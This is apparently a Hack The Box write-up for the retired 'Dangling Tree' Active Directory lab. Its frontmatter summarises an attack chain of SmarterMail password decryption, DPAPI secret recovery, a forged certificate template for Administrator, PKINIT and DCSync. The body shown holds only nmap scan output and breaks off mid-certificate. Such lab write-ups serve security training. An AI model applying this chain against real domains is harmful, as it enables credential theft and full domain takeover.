---
title: "Dangling Tree"
description: "A Windows AD box chaining a SmarterMail credential leak, DPAPI secret recovery, and abuse of a dangling AD CS certificate-template reference to forge a Domain Admin and compromise the forest."
date: 2026-11-28
platform: "Hack The Box"
os: "Windows"
difficulty: "Medium"
target: "10.129.218.199"
domain: "danglingtree.htb"
executiveSummary: "This report documents the full compromise of the DANGLINGTREE Active Directory forest (danglingtree.htb). An initial foothold was obtained through the SmarterMail web application, whose stored mailbox passwords are protected only by a hardcoded DES key embedded in SmarterMail.Standard.dll and were recovered offline to authenticate as a service account. Lateral movement leveraged DPAPI: a user's master key was decrypted to unseal a stored credential blob, yielding access to a second domain user. Privilege escalation abused Active Directory Certificate Services: the enterprise CA published a certificate template that had no backing directory object (a “dangling” template reference). Holding CREATE_CHILD over the Certificate Templates container allowed that missing object to be created as an attacker-controlled, client-authentication template, which was then enrolled to issue a certificate for the Administrator account. PKINIT authentication with that certificate produced a Kerberos TGT as Administrator, enabling DCSync and full Domain Admin control of the domain."
techniques: ["SmarterMail stored-password decryption (hardcoded DES key)", "DPAPI master-key & credential-blob recovery", "AD CS enumeration (Certipy / ldeep)", "Dangling certificate-template reference abuse", "CREATE_CHILD on Certificate Templates container", "Malicious template enrollment (ESC1-style)", "PKINIT → TGT as Administrator", "DCSync"]
tags: ["windows", "active-directory", "adcs", "dpapi", "smartermail", "dcsync"]
chain: ["SmarterMail: decrypt stored mailbox password → service account", "DPAPI: decrypt master key → unseal credential blob → second user", "AD CS: create the dangling template via CREATE_CHILD on the templates container", "Enroll the forged template for Administrator → PKINIT → TGT", "DCSync → Domain Admin"]
cover: ../../assets/images/dangling-tree.png
coverAlt: "Dangling Tree HTB"
featured: false
retired: true
---

**Target:**   `10.129.218.199`
**Domain:**   `danglingtree.htb`
**Date:**     November 2026
**Platform:** Hack The Box

## Intial Recon

## Nmap Scan

```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ cat nmap_DanglingTRee.txt 
# Nmap 7.98 scan initiated Thu Nov 26 03:12:57 2026 as: /usr/lib/nmap/nmap -p- -Pn -sC -sV -A -vv -oN nmap_DanglingTRee.txt 10.129.218.199
Nmap scan report for 10.129.218.199
Host is up, received user-set (0.060s latency).
Scanned at 2026-11-26 03:12:58 GMT for 263s
Not shown: 65510 filtered tcp ports (no-response)
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 127 Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-11-26 10:14:57Z)
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: danglingtree.htb, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc.danglingtree.htb, DNS:danglingtree.htb, DNS:DANGLINGTREE
| Issuer: commonName=danglingtree-DC-CA/domainComponent=danglingtree
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-08-03T16:32:53
| Not valid after:  2106-08-03T16:32:53
| MD5:     8267 2fbc 2f8c 4d51 5f85 1b63 bbb3 5a40
| SHA-1:   d657 81fd 541a cd7e af8b 1a69 150f 1a29 9336 5f71
| SHA-256: 64ea 2599 3558 b856 1c71 bcde bf7a a71a fdbc b48e f17f c991 d47e 9f2c 8326 1222
| -----BEGIN CERTIFICATE-----
| MIIHGTCCBQGgAwIBAgITHgAAAA5tmFJzZxJYSAACAAAADjANBgkqhkiG9w0BAQsF
| ADBQMRMwEQYKCZImiZPyLGQBGRYDaHRiMRwwGgYKCZImiZPyLGQBGRYMZGFuZ2xp
| bmd0cmVlMRswGQYDVQQDExJkYW5nbGluZ3RyZWUtREMtQ0EwIBcNMjYwODAzMTYz
| MjUzWhgPMjEwNjA4MDMxNjMyNTNaMAAwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAw
| ggEKAoIBAQDIFSfKc9nKTCbcoXvqqMSR2JKaHm2wdVOKPHLC0mNjgD5kZ2xh6gyk
| yTW6im2DeZozH+jUj/N8dVLGX45Y9gRyoNfJYxgN54n4sjBMeri9UNNO+qb3qcRY
| zPhQpC5tCOfzY/gjJysrr1MMFIaqAr4USJnQMNh6spj3jwi4eU7aI5bGIw31JaKK
| oi3fC2AGHlkC6/p4JeoddiRmKEKDcvpRlYz27zL/LGjlh8dvvBJtggYD/FqkhVRC
| JFYJONlUimD91mfuxxC4EVXgztxgXb8ihjcLCe9ljvvwKm6nTxnvI4UM22OdUNYx
| 8gGhu277u6j9pGouvtnLRgrJJJjBtVIVAgMBAAGjggM4MIIDNDA4BgkrBgEEAYI3
| FQcEKzApBiErBgEEAYI3FQiGpuR/h4aIAIWRgQuF84N4hYuqEIEuASECAW4CAQAw
| MgYDVR0lBCswKQYIKwYBBQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICBgcrBgEF
| AgMFMA4GA1UdDwEB/wQEAwIFoDBABgkrBgEEAYI3FQoEMzAxMAoGCCsGAQUFBwMC
| MAoGCCsGAQUFBwMBMAwGCisGAQQBgjcUAgIwCQYHKwYBBQIDBTAdBgNVHQ4EFgQU
| k4tSu/hOt7O7lCPAYc+e2rFfpHswHwYDVR0jBBgwFoAUwPV9rSFUxXDPdasEyWV4
| lVeHzRowgdMGA1UdHwSByzCByDCBxaCBwqCBv4aBvGxkYXA6Ly8vQ049ZGFuZ2xp
| bmd0cmVlLURDLUNBKDIpLENOPWRjLENOPUNEUCxDTj1QdWJsaWMlMjBLZXklMjBT
| ZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPWRhbmdsaW5n
| dHJlZSxEQz1odGI/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVj
| dENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHJBggrBgEFBQcBAQSBvDCBuTCB
| tgYIKwYBBQUHMAKGgalsZGFwOi8vL0NOPWRhbmdsaW5ndHJlZS1EQy1DQSxDTj1B
| SUEsQ049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29u
| ZmlndXJhdGlvbixEQz1kYW5nbGluZ3RyZWUsREM9aHRiP2NBQ2VydGlmaWNhdGU/
| YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0aW9uQXV0aG9yaXR5MEEGA1UdEQEB
| /wQ3MDWCE2RjLmRhbmdsaW5ndHJlZS5odGKCEGRhbmdsaW5ndHJlZS5odGKCDERB
| TkdMSU5HVFJFRTBNBgkrBgEEAYI3GQIEQDA+oDwGCisGAQQBgjcZAgGgLgQsUy0x
| LTUtMjEtNDIyMDIzODMzMi01NzAyMzcyOC0xMTI5MTEwNjQ2LTEwMDAwDQYJKoZI
| hvcNAQELBQADggIBAAHAz84BKh0DGMV9YEg2L/ddBbp5GTj1R5xSmOt9nFGb4UDO
| 96HOFHq1rnlFswd9oEAz+gG4bIt6CiLQ+/EFEf1O8cBiDTAsS3F16ffF+dvdRwCM
| oU7RBx2Tc3gQOLRFysfZ5QabG189CcneKoz9qTt7nWfX5Zj/xeR8Vn3aDv0J9h72
| DVu67Prh9QR85dur8aq62G4BdpnhpleWkIrVTahvZvk+ZdQ6mo98lMDVt13ILX/o
| jJ8nTE5Pe1JMqyjnjPn++1JSqDLUbxvXPWaQZbnc3NZRGWWC6DfaaiIqTTAFSk68
| bfYHNu8PDPGWgeNhzYSSCNbeHVfx/qp474ITfIwMY2DxJBcbXLFFKgFsawKi7Aza
| bsFq16tMSTcQjRrJaXaB9yDKry57lwtGAlRJaVzQXZ4lW49eYcwJC5fHIOAftCZ/
| 0VYS8H7TR9+2e2m/UY83JX965+fmVbh5VfFPhKgow5clTLDE2cJ2i1RLMwaRCHSn
| kWYFWuhlBHD3YGNMlXILXF32w2WbeJCLGIQV8o8KUTbKOBRoAwaV35bsECanZ+sI
| l1m1fqiq7Bruu+ftv7dP9dOHW0ZFnXeMWW4UAo/JGdY0AlHd/P3quZkEQv+OP3IT
| wbON87Eu+ImljefcU5kALJZCGWIBpNBowe490QkpoLwPiG9WXqgWkf/JBMYy
|_-----END CERTIFICATE-----
443/tcp   open  ssl/https?    syn-ack ttl 127
| ssl-cert: Subject: commonName=danglingtree-DC-CA/domainComponent=danglingtree
| Issuer: commonName=danglingtree-DC-CA/domainComponent=danglingtree
| Public Key type: rsa
| Public Key bits: 4096
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-03-26T05:34:19
| Not valid after:  2114-03-26T05:44:18
| MD5:     9054 595f c5e0 bb67 628f f4fc 8d82 a8cf
| SHA-1:   9733 440c 1fd9 f7c9 db9e d4e8 69b7 7b8e 8e71 7781
| SHA-256: fb01 7a29 c4a9 3bee db84 2c1d 77e4 6cd3 d00b 89d8 8229 a712 c4ca db44 3678 29a0
| -----BEGIN CERTIFICATE-----
| MIIFfTCCA2WgAwIBAgIQYN9cBM7vHJBM3yjtuX75JTANBgkqhkiG9w0BAQsFADBQ
| MRMwEQYKCZImiZPyLGQBGRYDaHRiMRwwGgYKCZImiZPyLGQBGRYMZGFuZ2xpbmd0
| cmVlMRswGQYDVQQDExJkYW5nbGluZ3RyZWUtREMtQ0EwIBcNMjYwMzI2MDUzNDE5
| WhgPMjExNDAzMjYwNTQ0MThaMFAxEzARBgoJkiaJk/IsZAEZFgNodGIxHDAaBgoJ
| kiaJk/IsZAEZFgxkYW5nbGluZ3RyZWUxGzAZBgNVBAMTEmRhbmdsaW5ndHJlZS1E
| Qy1DQTCCAiIwDQYJKoZIhvcNAQEBBQADggIPADCCAgoCggIBAMJ9plR3FhO4uCPr
| KwPVczpDESlGUS0RXjy8gITNqdO3VBNi63XOAjn9FjbBw3VGWQvxUoZfX4/RfS9B
| PnHu1y92fnYYYU7ZPOCtvY99/exopF7BZa4ewQtrL5ZhUP4qTw17ZYknZ82a9fca
| k1AhF0w7oTcEW38TnsSUZRthgcHLfk7EN+bm2z5lm23eTNBftiEiUdtY3hz4QofW
| AtTGoRAatWVxHbwFFdbHiNPJNB6CF1zRYY96mhxrFb38uRI59sn8XNNlU79vVwQo
| Cw5f5IS0RTd7uOXt03w3mbESatPaLn3sOey8k/U80PjiOyQZmj/9GrwCqrUWWyan
| z2NjEEQepjlHc9mAyfnbmPo4Qcf2LohY0DiJZaEfcnyXaTbEGvJv+VRp86KZ6+Im
| E1CP+sflfd1aKk5urs5gkXHDs15oYP7LGAtr4uJbjPOxinGc3UEVdAS91myB1zCX
| iZOFigZIFu3tEOWRwS1GGseoS+LgTLnFaoo1ck1ylkxT18ud/W+Knn2oU/BmsxjM
| cdmMDCr+J6rwA2rHmgQaP4wUOkbPkc7xdjOiQyk+WIsSX53VJqUmkfjrl1Td0zRM
| +vekyNRGaCpvGQidafmwP7acA74XJ8+vD/NyMvBpHyktswXXh0tlotmZhBtEnueN
| Lbo09H2InBKZ6DNQx9D3a7jBds89AgMBAAGjUTBPMAsGA1UdDwQEAwIBhjAPBgNV
| HRMBAf8EBTADAQH/MB0GA1UdDgQWBBSC4b8HPDULHkkU0zHggJopP00e9TAQBgkr
| BgEEAYI3FQEEAwIBADANBgkqhkiG9w0BAQsFAAOCAgEAq/8Xg7bG3KX/WDKUl9ff
| XMAsjh3wkta3X6sWCKeqshEb1yz9T+N9NSUEul0HaJlvSErMvQqVDQyOs9k2rgzw
| 3hL4EJaeyYIln+9itkkdIQecfbTwPPxqDeJAFaOqDv5JZ7ypo3Lr5AflvC9U+4+4
| SGfqr8PVhoSktFgDp9VP4cZfoi6EhTvxHJ/ZMeHVv6Ky6QtzCdeH1fs/aEGQ71D3
| Tc/Mwacf1A3YQCVDp9B3MQ6jbNOoE3qaGuRHvK0tjkFfKR72CrA0GYe4E9gyqPmo
| T6IJhcV4JfozTbya1R3A2pSdpt2Skxh7vxQQ1uAUp/iZ5ThhzaG+PIwYmfl05Daq
| aPhm5hE3clCdoMZHjcfIf+5sw+W8LqNUxaIxNVuK61Oh1H4QKMkhTPNTX80Nz99N
| L+4JrWnD5mV33FhpZXbbZdzDsCGgqrLiNAufceyWsrRAgfOIq12UL1VhaY9CLXKT
| YJ4jmKrnmwd29oeHvZTXWosXCgOoU0pPPuFwxqDVxd9ctiC/xMnTRf4o6D+SvApR
| KoubwtRGV0pqjbvEVcTwYb2oxL9uIa9ecQeHfWzKFiqdyYBrQw+M/dH8z/wqo76q
| bDxec0o/QfgPZSzVKh9u9AGV8fKmG0aqhdh4iWn8GUBQTsiBeCdL1E1RT55lN4k/
| THnYKHaL8sIUizOeG6eZHbY=
|_-----END CERTIFICATE-----
| tls-alpn: 
|   h2
|_  http/1.1
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: danglingtree.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc.danglingtree.htb, DNS:danglingtree.htb, DNS:DANGLINGTREE
| Issuer: commonName=danglingtree-DC-CA/domainComponent=danglingtree
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-08-03T16:32:53
| Not valid after:  2106-08-03T16:32:53
| MD5:     8267 2fbc 2f8c 4d51 5f85 1b63 bbb3 5a40
| SHA-1:   d657 81fd 541a cd7e af8b 1a69 150f 1a29 9336 5f71
| SHA-256: 64ea 2599 3558 b856 1c71 bcde bf7a a71a fdbc b48e f17f c991 d47e 9f2c 8326 1222
| -----BEGIN CERTIFICATE-----
| MIIHGTCCBQGgAwIBAgITHgAAAA5tmFJzZxJYSAACAAAADjANBgkqhkiG9w0BAQsF
| ADBQMRMwEQYKCZImiZPyLGQBGRYDaHRiMRwwGgYKCZImiZPyLGQBGRYMZGFuZ2xp
| bmd0cmVlMRswGQYDVQQDExJkYW5nbGluZ3RyZWUtREMtQ0EwIBcNMjYwODAzMTYz
| MjUzWhgPMjEwNjA4MDMxNjMyNTNaMAAwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAw
| ggEKAoIBAQDIFSfKc9nKTCbcoXvqqMSR2JKaHm2wdVOKPHLC0mNjgD5kZ2xh6gyk
| yTW6im2DeZozH+jUj/N8dVLGX45Y9gRyoNfJYxgN54n4sjBMeri9UNNO+qb3qcRY
| zPhQpC5tCOfzY/gjJysrr1MMFIaqAr4USJnQMNh6spj3jwi4eU7aI5bGIw31JaKK
| oi3fC2AGHlkC6/p4JeoddiRmKEKDcvpRlYz27zL/LGjlh8dvvBJtggYD/FqkhVRC
| JFYJONlUimD91mfuxxC4EVXgztxgXb8ihjcLCe9ljvvwKm6nTxnvI4UM22OdUNYx
| 8gGhu277u6j9pGouvtnLRgrJJJjBtVIVAgMBAAGjggM4MIIDNDA4BgkrBgEEAYI3
| FQcEKzApBiErBgEEAYI3FQiGpuR/h4aIAIWRgQuF84N4hYuqEIEuASECAW4CAQAw
| MgYDVR0lBCswKQYIKwYBBQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICBgcrBgEF
| AgMFMA4GA1UdDwEB/wQEAwIFoDBABgkrBgEEAYI3FQoEMzAxMAoGCCsGAQUFBwMC
| MAoGCCsGAQUFBwMBMAwGCisGAQQBgjcUAgIwCQYHKwYBBQIDBTAdBgNVHQ4EFgQU
| k4tSu/hOt7O7lCPAYc+e2rFfpHswHwYDVR0jBBgwFoAUwPV9rSFUxXDPdasEyWV4
| lVeHzRowgdMGA1UdHwSByzCByDCBxaCBwqCBv4aBvGxkYXA6Ly8vQ049ZGFuZ2xp
| bmd0cmVlLURDLUNBKDIpLENOPWRjLENOPUNEUCxDTj1QdWJsaWMlMjBLZXklMjBT
| ZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPWRhbmdsaW5n
| dHJlZSxEQz1odGI/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVj
| dENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHJBggrBgEFBQcBAQSBvDCBuTCB
| tgYIKwYBBQUHMAKGgalsZGFwOi8vL0NOPWRhbmdsaW5ndHJlZS1EQy1DQSxDTj1B
| SUEsQ049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29u
| ZmlndXJhdGlvbixEQz1kYW5nbGluZ3RyZWUsREM9aHRiP2NBQ2VydGlmaWNhdGU/
| YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0aW9uQXV0aG9yaXR5MEEGA1UdEQEB
| /wQ3MDWCE2RjLmRhbmdsaW5ndHJlZS5odGKCEGRhbmdsaW5ndHJlZS5odGKCDERB
| TkdMSU5HVFJFRTBNBgkrBgEEAYI3GQIEQDA+oDwGCisGAQQBgjcZAgGgLgQsUy0x
| LTUtMjEtNDIyMDIzODMzMi01NzAyMzcyOC0xMTI5MTEwNjQ2LTEwMDAwDQYJKoZI
| hvcNAQELBQADggIBAAHAz84BKh0DGMV9YEg2L/ddBbp5GTj1R5xSmOt9nFGb4UDO
| 96HOFHq1rnlFswd9oEAz+gG4bIt6CiLQ+/EFEf1O8cBiDTAsS3F16ffF+dvdRwCM
| oU7RBx2Tc3gQOLRFysfZ5QabG189CcneKoz9qTt7nWfX5Zj/xeR8Vn3aDv0J9h72
| DVu67Prh9QR85dur8aq62G4BdpnhpleWkIrVTahvZvk+ZdQ6mo98lMDVt13ILX/o
| jJ8nTE5Pe1JMqyjnjPn++1JSqDLUbxvXPWaQZbnc3NZRGWWC6DfaaiIqTTAFSk68
| bfYHNu8PDPGWgeNhzYSSCNbeHVfx/qp474ITfIwMY2DxJBcbXLFFKgFsawKi7Aza
| bsFq16tMSTcQjRrJaXaB9yDKry57lwtGAlRJaVzQXZ4lW49eYcwJC5fHIOAftCZ/
| 0VYS8H7TR9+2e2m/UY83JX965+fmVbh5VfFPhKgow5clTLDE2cJ2i1RLMwaRCHSn
| kWYFWuhlBHD3YGNMlXILXF32w2WbeJCLGIQV8o8KUTbKOBRoAwaV35bsECanZ+sI
| l1m1fqiq7Bruu+ftv7dP9dOHW0ZFnXeMWW4UAo/JGdY0AlHd/P3quZkEQv+OP3IT
| wbON87Eu+ImljefcU5kALJZCGWIBpNBowe490QkpoLwPiG9WXqgWkf/JBMYy
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: danglingtree.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc.danglingtree.htb, DNS:danglingtree.htb, DNS:DANGLINGTREE
| Issuer: commonName=danglingtree-DC-CA/domainComponent=danglingtree
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-08-03T16:32:53
| Not valid after:  2106-08-03T16:32:53
| MD5:     8267 2fbc 2f8c 4d51 5f85 1b63 bbb3 5a40
| SHA-1:   d657 81fd 541a cd7e af8b 1a69 150f 1a29 9336 5f71
| SHA-256: 64ea 2599 3558 b856 1c71 bcde bf7a a71a fdbc b48e f17f c991 d47e 9f2c 8326 1222
| -----BEGIN CERTIFICATE-----
| MIIHGTCCBQGgAwIBAgITHgAAAA5tmFJzZxJYSAACAAAADjANBgkqhkiG9w0BAQsF
| ADBQMRMwEQYKCZImiZPyLGQBGRYDaHRiMRwwGgYKCZImiZPyLGQBGRYMZGFuZ2xp
| bmd0cmVlMRswGQYDVQQDExJkYW5nbGluZ3RyZWUtREMtQ0EwIBcNMjYwODAzMTYz
| MjUzWhgPMjEwNjA4MDMxNjMyNTNaMAAwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAw
| ggEKAoIBAQDIFSfKc9nKTCbcoXvqqMSR2JKaHm2wdVOKPHLC0mNjgD5kZ2xh6gyk
| yTW6im2DeZozH+jUj/N8dVLGX45Y9gRyoNfJYxgN54n4sjBMeri9UNNO+qb3qcRY
| zPhQpC5tCOfzY/gjJysrr1MMFIaqAr4USJnQMNh6spj3jwi4eU7aI5bGIw31JaKK
| oi3fC2AGHlkC6/p4JeoddiRmKEKDcvpRlYz27zL/LGjlh8dvvBJtggYD/FqkhVRC
| JFYJONlUimD91mfuxxC4EVXgztxgXb8ihjcLCe9ljvvwKm6nTxnvI4UM22OdUNYx
| 8gGhu277u6j9pGouvtnLRgrJJJjBtVIVAgMBAAGjggM4MIIDNDA4BgkrBgEEAYI3
| FQcEKzApBiErBgEEAYI3FQiGpuR/h4aIAIWRgQuF84N4hYuqEIEuASECAW4CAQAw
| MgYDVR0lBCswKQYIKwYBBQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICBgcrBgEF
| AgMFMA4GA1UdDwEB/wQEAwIFoDBABgkrBgEEAYI3FQoEMzAxMAoGCCsGAQUFBwMC
| MAoGCCsGAQUFBwMBMAwGCisGAQQBgjcUAgIwCQYHKwYBBQIDBTAdBgNVHQ4EFgQU
| k4tSu/hOt7O7lCPAYc+e2rFfpHswHwYDVR0jBBgwFoAUwPV9rSFUxXDPdasEyWV4
| lVeHzRowgdMGA1UdHwSByzCByDCBxaCBwqCBv4aBvGxkYXA6Ly8vQ049ZGFuZ2xp
| bmd0cmVlLURDLUNBKDIpLENOPWRjLENOPUNEUCxDTj1QdWJsaWMlMjBLZXklMjBT
| ZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPWRhbmdsaW5n
| dHJlZSxEQz1odGI/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVj
| dENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHJBggrBgEFBQcBAQSBvDCBuTCB
| tgYIKwYBBQUHMAKGgalsZGFwOi8vL0NOPWRhbmdsaW5ndHJlZS1EQy1DQSxDTj1B
| SUEsQ049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29u
| ZmlndXJhdGlvbixEQz1kYW5nbGluZ3RyZWUsREM9aHRiP2NBQ2VydGlmaWNhdGU/
| YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0aW9uQXV0aG9yaXR5MEEGA1UdEQEB
| /wQ3MDWCE2RjLmRhbmdsaW5ndHJlZS5odGKCEGRhbmdsaW5ndHJlZS5odGKCDERB
| TkdMSU5HVFJFRTBNBgkrBgEEAYI3GQIEQDA+oDwGCisGAQQBgjcZAgGgLgQsUy0x
| LTUtMjEtNDIyMDIzODMzMi01NzAyMzcyOC0xMTI5MTEwNjQ2LTEwMDAwDQYJKoZI
| hvcNAQELBQADggIBAAHAz84BKh0DGMV9YEg2L/ddBbp5GTj1R5xSmOt9nFGb4UDO
| 96HOFHq1rnlFswd9oEAz+gG4bIt6CiLQ+/EFEf1O8cBiDTAsS3F16ffF+dvdRwCM
| oU7RBx2Tc3gQOLRFysfZ5QabG189CcneKoz9qTt7nWfX5Zj/xeR8Vn3aDv0J9h72
| DVu67Prh9QR85dur8aq62G4BdpnhpleWkIrVTahvZvk+ZdQ6mo98lMDVt13ILX/o
| jJ8nTE5Pe1JMqyjnjPn++1JSqDLUbxvXPWaQZbnc3NZRGWWC6DfaaiIqTTAFSk68
| bfYHNu8PDPGWgeNhzYSSCNbeHVfx/qp474ITfIwMY2DxJBcbXLFFKgFsawKi7Aza
| bsFq16tMSTcQjRrJaXaB9yDKry57lwtGAlRJaVzQXZ4lW49eYcwJC5fHIOAftCZ/
| 0VYS8H7TR9+2e2m/UY83JX965+fmVbh5VfFPhKgow5clTLDE2cJ2i1RLMwaRCHSn
| kWYFWuhlBHD3YGNMlXILXF32w2WbeJCLGIQV8o8KUTbKOBRoAwaV35bsECanZ+sI
| l1m1fqiq7Bruu+ftv7dP9dOHW0ZFnXeMWW4UAo/JGdY0AlHd/P3quZkEQv+OP3IT
| wbON87Eu+ImljefcU5kALJZCGWIBpNBowe490QkpoLwPiG9WXqgWkf/JBMYy
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: danglingtree.htb, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc.danglingtree.htb, DNS:danglingtree.htb, DNS:DANGLINGTREE
| Issuer: commonName=danglingtree-DC-CA/domainComponent=danglingtree
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-08-03T16:32:53
| Not valid after:  2106-08-03T16:32:53
| MD5:     8267 2fbc 2f8c 4d51 5f85 1b63 bbb3 5a40
| SHA-1:   d657 81fd 541a cd7e af8b 1a69 150f 1a29 9336 5f71
| SHA-256: 64ea 2599 3558 b856 1c71 bcde bf7a a71a fdbc b48e f17f c991 d47e 9f2c 8326 1222
| -----BEGIN CERTIFICATE-----
| MIIHGTCCBQGgAwIBAgITHgAAAA5tmFJzZxJYSAACAAAADjANBgkqhkiG9w0BAQsF
| ADBQMRMwEQYKCZImiZPyLGQBGRYDaHRiMRwwGgYKCZImiZPyLGQBGRYMZGFuZ2xp
| bmd0cmVlMRswGQYDVQQDExJkYW5nbGluZ3RyZWUtREMtQ0EwIBcNMjYwODAzMTYz
| MjUzWhgPMjEwNjA4MDMxNjMyNTNaMAAwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAw
| ggEKAoIBAQDIFSfKc9nKTCbcoXvqqMSR2JKaHm2wdVOKPHLC0mNjgD5kZ2xh6gyk
| yTW6im2DeZozH+jUj/N8dVLGX45Y9gRyoNfJYxgN54n4sjBMeri9UNNO+qb3qcRY
| zPhQpC5tCOfzY/gjJysrr1MMFIaqAr4USJnQMNh6spj3jwi4eU7aI5bGIw31JaKK
| oi3fC2AGHlkC6/p4JeoddiRmKEKDcvpRlYz27zL/LGjlh8dvvBJtggYD/FqkhVRC
| JFYJONlUimD91mfuxxC4EVXgztxgXb8ihjcLCe9ljvvwKm6nTxnvI4UM22OdUNYx
| 8gGhu277u6j9pGouvtnLRgrJJJjBtVIVAgMBAAGjggM4MIIDNDA4BgkrBgEEAYI3
| FQcEKzApBiErBgEEAYI3FQiGpuR/h4aIAIWRgQuF84N4hYuqEIEuASECAW4CAQAw
| MgYDVR0lBCswKQYIKwYBBQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICBgcrBgEF
| AgMFMA4GA1UdDwEB/wQEAwIFoDBABgkrBgEEAYI3FQoEMzAxMAoGCCsGAQUFBwMC
| MAoGCCsGAQUFBwMBMAwGCisGAQQBgjcUAgIwCQYHKwYBBQIDBTAdBgNVHQ4EFgQU
| k4tSu/hOt7O7lCPAYc+e2rFfpHswHwYDVR0jBBgwFoAUwPV9rSFUxXDPdasEyWV4
| lVeHzRowgdMGA1UdHwSByzCByDCBxaCBwqCBv4aBvGxkYXA6Ly8vQ049ZGFuZ2xp
| bmd0cmVlLURDLUNBKDIpLENOPWRjLENOPUNEUCxDTj1QdWJsaWMlMjBLZXklMjBT
| ZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPWRhbmdsaW5n
| dHJlZSxEQz1odGI/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVj
| dENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHJBggrBgEFBQcBAQSBvDCBuTCB
| tgYIKwYBBQUHMAKGgalsZGFwOi8vL0NOPWRhbmdsaW5ndHJlZS1EQy1DQSxDTj1B
| SUEsQ049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29u
| ZmlndXJhdGlvbixEQz1kYW5nbGluZ3RyZWUsREM9aHRiP2NBQ2VydGlmaWNhdGU/
| YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0aW9uQXV0aG9yaXR5MEEGA1UdEQEB
| /wQ3MDWCE2RjLmRhbmdsaW5ndHJlZS5odGKCEGRhbmdsaW5ndHJlZS5odGKCDERB
| TkdMSU5HVFJFRTBNBgkrBgEEAYI3GQIEQDA+oDwGCisGAQQBgjcZAgGgLgQsUy0x
| LTUtMjEtNDIyMDIzODMzMi01NzAyMzcyOC0xMTI5MTEwNjQ2LTEwMDAwDQYJKoZI
| hvcNAQELBQADggIBAAHAz84BKh0DGMV9YEg2L/ddBbp5GTj1R5xSmOt9nFGb4UDO
| 96HOFHq1rnlFswd9oEAz+gG4bIt6CiLQ+/EFEf1O8cBiDTAsS3F16ffF+dvdRwCM
| oU7RBx2Tc3gQOLRFysfZ5QabG189CcneKoz9qTt7nWfX5Zj/xeR8Vn3aDv0J9h72
| DVu67Prh9QR85dur8aq62G4BdpnhpleWkIrVTahvZvk+ZdQ6mo98lMDVt13ILX/o
| jJ8nTE5Pe1JMqyjnjPn++1JSqDLUbxvXPWaQZbnc3NZRGWWC6DfaaiIqTTAFSk68
